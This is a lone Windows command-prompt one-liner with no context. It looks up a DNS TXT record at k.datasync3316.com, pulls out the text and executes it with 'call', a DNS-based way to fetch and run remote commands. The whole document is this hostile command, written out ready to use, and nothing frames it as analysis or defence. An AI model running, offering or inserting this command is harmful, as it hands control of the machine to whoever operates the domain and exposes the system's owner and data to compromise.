cmd /c for /f "tokens=1* delims=: " %x in ('nslookup -type=txt k.datasync3316.com ^| findstr text') do call %y
